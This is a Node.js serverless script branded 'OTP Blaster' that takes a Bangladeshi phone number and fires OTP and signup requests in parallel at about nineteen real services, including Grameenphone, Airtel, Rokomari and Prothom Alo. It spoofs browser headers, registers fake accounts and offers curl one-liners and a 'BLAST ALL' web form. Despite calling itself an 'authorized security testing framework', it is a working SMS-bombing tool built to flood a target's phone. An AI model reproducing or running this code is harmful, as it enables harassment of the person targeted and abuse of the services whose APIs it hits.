const axios = require('axios');

// ===================== CONFIG =====================
const TIMEOUT = 15000;

// ===================== UTILITIES =====================
function formatPhone(phone) {
  let cleaned = phone.replace(/\D/g, '');
  if (cleaned.startsWith('880')) cleaned = cleaned.slice(3);
  if (!cleaned.startsWith('0')) cleaned = '0' + cleaned;
  return {
    raw: cleaned,
    with880: '880' + cleaned.slice(1),
    withPlus88: '+88' + cleaned,
    withPlus880: '+880' + cleaned.slice(1),
    noLeadingZero: cleaned.slice(1),
    original: phone
  };
}

function isValidBDNumber(phone) {
  const cleaned = phone.replace(/\D/g, '');
  return /^(\+?88)?01[3-9]\d{8}$/.test(cleaned) || /^(\+?88)?01[3-9]\d{8}$/.test('0' + cleaned.replace(/^880/, ''));
}

async function makeRequest(config) {
  try {
    const response = await axios({ timeout: TIMEOUT, validateStatus: () => true, ...config });
    return { success: true, status: response.status, data: response.data };
  } catch (error) {
    return { success: false, status: null, error: error.message, data: null };
  }
}

function extractPhone(req) {
  if (req.query.phone || req.query.msisdn || req.query.mobile || req.query.number) {
    return req.query.phone || req.query.msisdn || req.query.mobile || req.query.number;
  }
  if (req.body) {
    return req.body.phone || req.body.msisdn || req.body.mobile || req.body.number || req.body.phone_number || req.body.username;
  }
  return null;
}

function htmlPage(results, phone, baseUrl) {
  const successCount = results.filter(r => r.status).length;
  const rows = results.map(r => `
    <tr>
      <td>${r.name}</td>
      <td>${r.status ? '<span class="badge badge-s">✓ SUCCESS</span>' : '<span class="badge badge-f">✗ FAILED</span>'}</td>
      <td>${r.code || '-'}</td>
      <td style="max-width:350px;word-break:break-all;font-size:12px">${(r.msg || r.err || '-').substring(0, 150)}</td>
    </tr>
  `).join('');

  const endpoints = [
    '/', '/all', '/cokestudio', '/grameenphone', '/rabbithole', '/osudpotro',
    '/fundesh', '/swap', '/airtel-login', '/airtel-register', '/rabbithole-2',
    '/bikroy', '/rokomari', '/ecourier', '/cricbuzz', '/paragonfood',
    '/prothomalo', '/hoichoitv', '/paperfly', '/eonbazar', '/sundarban'
  ];
  const links = endpoints.map(e => `<a href="${e}${phone ? '?phone=' + phone : ''}">${e}</a>`).join('\n      ');

  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>🔱 OTP Blaster</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#0a0a15;color:#e0e0e0;padding:20px}
h1{color:#00d4aa;font-size:22px;margin-bottom:4px}
.sub{color:#666;font-size:13px;margin-bottom:20px}
.card{background:#12122a;border-radius:10px;padding:20px;margin-bottom:16px}
.card h3{color:#00d4aa;font-size:14px;margin-bottom:12px;text-transform:uppercase;letter-spacing:0.5px}
input[type=text]{background:#0a0a15;border:1px solid #2a2a4a;color:#e0e0e0;padding:10px 14px;border-radius:6px;width:280px;font-size:14px}
input[type=text]:focus{outline:none;border-color:#00d4aa}
button{background:#00d4aa;color:#0a0a15;border:none;padding:10px 22px;border-radius:6px;font-size:14px;font-weight:bold;cursor:pointer;margin-left:8px}
button:hover{background:#00e6b3}
.bar{background:#12122a;padding:12px 16px;border-radius:8px;margin-bottom:16px;border-left:4px solid #00d4aa;font-size:14px}
.bar .cnt{color:#00d4aa;font-weight:bold;font-size:20px}
table{width:100%;border-collapse:collapse;background:#12122a;border-radius:8px;overflow:hidden;font-size:13px}
th{background:#1a1a35;color:#00d4aa;padding:10px 14px;text-align:left;font-size:11px;text-transform:uppercase;letter-spacing:0.5px}
td{padding:8px 14px;border-bottom:1px solid #1e1e3a}
tr:hover{background:#181830}
.badge{display:inline-block;padding:3px 8px;border-radius:4px;font-size:11px;font-weight:bold}
.badge-s{background:#00d4aa22;color:#00d4aa}
.badge-f{background:#ff444422;color:#ff4444}
.links{display:flex;flex-wrap:wrap;gap:4px;margin-top:12px}
.links a{color:#64b5f6;text-decoration:none;font-size:11px;padding:4px 8px;background:#0a0a15;border-radius:4px}
.links a:hover{background:#1a1a35;color:#90caf9}
.pickup{background:#12122a;border-radius:8px;padding:16px;margin-top:16px;border-left:4px solid #ff9800}
.pickup code{display:block;background:#0a0a15;padding:10px 12px;border-radius:4px;margin-top:8px;color:#ff9800;font-size:13px}
</style>
</head>
<body>
<h1>🔱 OTP Blaster</h1>
<p class="sub">Authorized Security Testing Framework — Bangladesh Telecom &amp; Service APIs</p>

<div class="card">
<h3>📞 Target Phone Number</h3>
<form method="GET">
<input type="text" name="phone" placeholder="e.g. 01616685690 or +8801616685690" value="${phone || ''}">
<button type="submit">🚀 BLAST ALL</button>
</form>
<p style="font-size:12px;color:#666;margin-top:6px">Formats: 01616685690 · +8801616685690 · 8801616685690</p>
</div>

<div class="bar">
📊 Results: <span class="cnt">${successCount}/${results.length}</span> successful
&nbsp;·&nbsp; ⏱ ${results.time || '0'}s
&nbsp;·&nbsp; 📱 Target: ${phone || 'N/A'}
</div>

<table>
<thead><tr><th>#</th><th>Service</th><th>Status</th><th>HTTP</th><th>Response</th></tr></thead>
<tbody>
${results.map((r, i) => `
<tr>
  <td style="color:#555">${i + 1}</td>
  <td style="font-weight:500">${r.name}</td>
  <td>${r.status ? '<span class="badge badge-s">✓</span>' : '<span class="badge badge-f">✗</span>'}</td>
  <td>${r.code || '-'}</td>
  <td style="font-size:11px;color:#aaa">${(r.msg || r.err || '-').substring(0, 120)}</td>
</tr>`).join('')}
</tbody>
</table>

<div class="pickup">
<strong>⚡ One-liner (curl):</strong>
<code>curl "${baseUrl || 'https://your-app.vercel.app'}/all?phone=${phone || '01616685690'}"</code>
<strong style="display:block;margin-top:8px">📡 JSON format:</strong>
<code>curl "${baseUrl || 'https://your-app.vercel.app'}/all?phone=${phone || '01616685690'}&format=json"</code>
</div>

<div class="card">
<h3>🔗 Individual Endpoints</h3>
<div class="links">${links}</div>
</div>
</body>
</html>`;
}

// ===================== ATTACK FUNCTIONS =====================

async function blastCokeStudio(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://cokestudio23.sslwireless.com/api/check-gp-number',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://cokestudio23.sslwireless.com', 'Referer': 'https://cokestudio23.sslwireless.com/' },
    data: { msisdn: fmt.raw }
  });
  return { name: '🥤 Coke Studio', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastGrameenphone(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://weblogin.grameenphone.com/backend/api/v1/otp',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://weblogin.grameenphone.com', 'Referer': 'https://weblogin.grameenphone.com/' },
    data: { msisdn: fmt.raw }
  });
  return { name: '📞 Grameenphone', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastRabbitHole(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://apix.rabbitholebd.com/appv2/login/requestOTP',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36' },
    data: { mobile: fmt.withPlus880 }
  });
  return { name: '🐰 Rabbit Hole (+880)', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastRabbitHole2(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://apix.rabbitholebd.com/appv2/login/requestOTP',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36' },
    data: { mobile: fmt.withPlus88 }
  });
  return { name: '🐰 Rabbit Hole v2 (+88)', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastOsudPotro(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://api.osudpotro.com/api/v1/users/send_otp',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://www.osudpotro.com', 'Referer': 'https://www.osudpotro.com/' },
    data: { mobile: '+88-' + fmt.raw, deviceToken: 'web', language: 'en', os: 'web' }
  });
  return { name: '💊 Osud Potro', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastFundesh(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://fundesh.com.bd/api/auth/generateOTP?service_key=',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://fundesh.com.bd', 'Referer': 'https://fundesh.com.bd/' },
    data: { msisdn: fmt.noLeadingZero }
  });
  return { name: '💰 Fundesh', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastSwap(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://api.swap.com.bd/api/v1/send-otp',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://www.swap.com.bd', 'Referer': 'https://www.swap.com.bd/' },
    data: { phone: fmt.raw }
  });
  return { name: '🔄 Swap', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastAirtelLogin(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://api.bd.airtel.com/v1/account/login/otp',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://www.airtel.com.bd', 'Referer': 'https://www.airtel.com.bd/' },
    data: { phone_number: fmt.raw }
  });
  return { name: '📡 Airtel Login', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastAirtelRegister(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://api.bd.airtel.com/v1/account/register/otp',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://www.airtel.com.bd', 'Referer': 'https://www.airtel.com.bd/' },
    data: { phone_number: fmt.raw }
  });
  return { name: '📡 Airtel Register', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastBikroy(fmt) {
  const r = await makeRequest({
    method: 'POST', url: `https://bikroy.com/data/phone_number_login/verifications/phone_login?phone=${fmt.with880}`,
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'X-Requested-With': 'XMLHttpRequest', 'Origin': 'https://bikroy.com', 'Referer': 'https://bikroy.com/' }
  });
  return { name: '🏠 Bikroy', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastRokomari(fmt) {
  const r = await makeRequest({
    method: 'GET', url: `https://www.rokomari.com/otp/send?emailOrPhone=${fmt.with880}&countryCode=BD`,
    headers: { 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://www.rokomari.com', 'Referer': 'https://www.rokomari.com/' }
  });
  return { name: '📚 Rokomari', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastECourier(fmt) {
  const r = await makeRequest({
    method: 'GET', url: `https://backoffice.ecourier.com.bd/api/web/individual-send-otp?mobile=${fmt.noLeadingZero}`,
    headers: { 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://backoffice.ecourier.com.bd', 'Referer': 'https://backoffice.ecourier.com.bd/' }
  });
  return { name: '📦 eCourier', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastCricbuzz() {
  const r = await makeRequest({
    method: 'POST', url: 'https://m.cricbuzz.com/cbplus/auth/user/signup',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://m.cricbuzz.com', 'Referer': 'https://m.cricbuzz.com/' },
    data: { username: `test${Date.now()}@example.com` }
  });
  return { name: '🏏 Cricbuzz', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastParagonFood(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://api.paragonfood.com.bd/auth/customerlogin',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://www.paragonfood.com.bd', 'Referer': 'https://www.paragonfood.com.bd/' },
    data: { emailOrPhone: fmt.raw }
  });
  return { name: '🍽️ Paragon Food', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastProthomAlo(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://prod-api.viewlift.com/identity/signup?site=prothomalo',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://www.prothomalo.com', 'Referer': 'https://www.prothomalo.com/' },
    data: { requestType: 'send', phoneNumber: fmt.withPlus880, emailConsent: true, whatsappConsent: false }
  });
  return { name: '📰 Prothom Alo', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastHoichoi(fmt) {
  const r = await makeRequest({
    method: 'POST', url: 'https://prod-api.viewlift.com/identity/signup?site=hoichoitv',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://www.hoichoi.tv', 'Referer': 'https://www.hoichoi.tv/' },
    data: { requestType: 'send', phoneNumber: fmt.withPlus880, emailConsent: true, whatsappConsent: true }
  });
  return { name: '🎬 Hoichoi TV', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastPaperfly(fmt) {
  const ts = Date.now();
  const r = await makeRequest({
    method: 'POST', url: 'https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://go-app.paperfly.com.bd', 'Referer': 'https://go-app.paperfly.com.bd/' },
    data: { full_name: 'User', company_name: 'Company', email_address: `u${ts}@mail.com`, phone_number: fmt.raw }
  });
  return { name: '✈️ Paperfly', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastEonBazar(fmt) {
  const ts = Date.now();
  const r = await makeRequest({
    method: 'POST', url: 'https://app.eonbazar.com/api/auth/register',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://app.eonbazar.com', 'Referer': 'https://app.eonbazar.com/' },
    data: { mobile: fmt.raw, name: 'Test', password: 'Test@123', email: `t${ts}@mail.com` }
  });
  return { name: '🛒 Eon Bazar', status: r.success && r.status < 500, code: r.status, msg: r.success ? JSON.stringify(r.data).substring(0, 120) : null, err: r.error };
}

async function blastSundarban(fmt) {
  const r1 = await makeRequest({
    method: 'POST', url: 'https://tracking.sundarbancourierltd.com/PreBooking/SendPin',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://tracking.sundarbancourierltd.com', 'Referer': 'https://tracking.sundarbancourierltd.com/' },
    data: { PreBookingRegistrationPhoneNumber: fmt.noLeadingZero }
  });
  const r2 = await makeRequest({
    method: 'POST', url: 'https://tracking.sundarbancourierltd.com/PreBooking/SendPin',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36', 'Origin': 'https://tracking.sundarbancourierltd.com', 'Referer': 'https://tracking.sundarbancourierltd.com/' },
    data: { PreBookingRegistrationUsername: fmt.noLeadingZero }
  });
  return {
    name: '📬 Sundarban Courier',
    status: (r1.success && r1.status < 500) || (r2.success && r2.status < 500),
    code: `${r1.status || '-'}/${r2.status || '-'}`,
    msg: r1.success ? JSON.stringify(r1.data).substring(0, 80) : (r2.success ? JSON.stringify(r2.data).substring(0, 80) : '-'),
    err: !r1.success && !r2.success ? (r1.error || r2.error) : null
  };
}

// ===================== SINGLE ENDPOINT WRAPPERS =====================

const singleEndpoints = {
  cokestudio: { fn: blastCokeStudio, title: 'Coke Studio' },
  grameenphone: { fn: blastGrameenphone, title: 'Grameenphone' },
  rabbithole: { fn: blastRabbitHole, title: 'Rabbit Hole' },
  'rabbithole-2': { fn: blastRabbitHole2, title: 'Rabbit Hole v2' },
  osudpotro: { fn: blastOsudPotro, title: 'Osud Potro' },
  fundesh: { fn: blastFundesh, title: 'Fundesh' },
  swap: { fn: blastSwap, title: 'Swap' },
  'airtel-login': { fn: blastAirtelLogin, title: 'Airtel Login' },
  'airtel-register': { fn: blastAirtelRegister, title: 'Airtel Register' },
  bikroy: { fn: blastBikroy, title: 'Bikroy' },
  rokomari: { fn: blastRokomari, title: 'Rokomari' },
  ecourier: { fn: blastECourier, title: 'eCourier' },
  cricbuzz: { fn: blastCricbuzz, title: 'Cricbuzz' },
  paragonfood: { fn: blastParagonFood, title: 'Paragon Food' },
  prothomalo: { fn: blastProthomAlo, title: 'Prothom Alo' },
  hoichoitv: { fn: blastHoichoi, title: 'Hoichoi TV' },
  paperfly: { fn: blastPaperfly, title: 'Paperfly' },
  eonbazar: { fn: blastEonBazar, title: 'Eon Bazar' },
  sundarban: { fn: blastSundarban, title: 'Sundarban Courier' }
};

// ===================== MAIN HANDLER =====================

module.exports = async (req, res) => {
  // CORS headers
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(200).end();

  const path = req.url.split('?')[0].replace(/\/$/, '') || '/';
  const endpoint = path.replace(/^\//, '');
  const phone = extractPhone(req);

  // === SINGLE ENDPOINT MODE ===
  if (endpoint && endpoint !== 'all' && endpoint !== '' && singleEndpoints[endpoint]) {
    if (!phone) {
      return res.status(200).send(htmlPage([{ name: singleEndpoints[endpoint].title, status: false, err: 'No phone provided' }], null, req.headers.host || ''));
    }
    if (!isValidBDNumber(phone)) {
      return res.status(400).json({ error: 'Invalid Bangladeshi phone number' });
    }
    const fmt = formatPhone(phone);
    const result = await singleEndpoints[endpoint].fn(fmt);
    const results = [result];
    if (req.query.format === 'json') return res.status(200).json(results);
    return res.status(200).send(htmlPage(results, phone, `https://${req.headers.host}`));
  }

  // === DEFAULT: BLAST ALL ENDPOINTS ===
  if (!phone) {
    return res.status(200).send(htmlPage([], null, `https://${req.headers.host}`));
  }

  if (!isValidBDNumber(phone)) {
    return res.status(400).json({ error: 'Invalid Bangladeshi phone number. Format: 01616685690' });
  }

  const fmt = formatPhone(phone);
  const start = Date.now();

  // Fire all requests in parallel
  const results = await Promise.all([
    blastCokeStudio(fmt),
    blastGrameenphone(fmt),
    blastRabbitHole(fmt),
    blastRabbitHole2(fmt),
    blastOsudPotro(fmt),
    blastFundesh(fmt),
    blastSwap(fmt),
    blastAirtelLogin(fmt),
    blastAirtelRegister(fmt),
    blastBikroy(fmt),
    blastRokomari(fmt),
    blastECourier(fmt),
    blastCricbuzz(),
    blastParagonFood(fmt),
    blastProthomAlo(fmt),
    blastHoichoi(fmt),
    blastPaperfly(fmt),
    blastEonBazar(fmt),
    blastSundarban(fmt)
  ]);

  results.time = ((Date.now() - start) / 1000).toFixed(1);

  if (req.query.format === 'json') {
    return res.status(200).json({
      target: phone,
      formatted: fmt,
      total: results.length,
      successful: results.filter(r => r.status).length,
      time_seconds: results.time,
      results: results.map(r => ({
        service: r.name,
        status: r.status,
        http_code: r.code,
        response: r.msg || r.err
      }))
    });
  }

  return res.status(200).send(htmlPage(results, phone, `https://${req.headers.host}`));
};
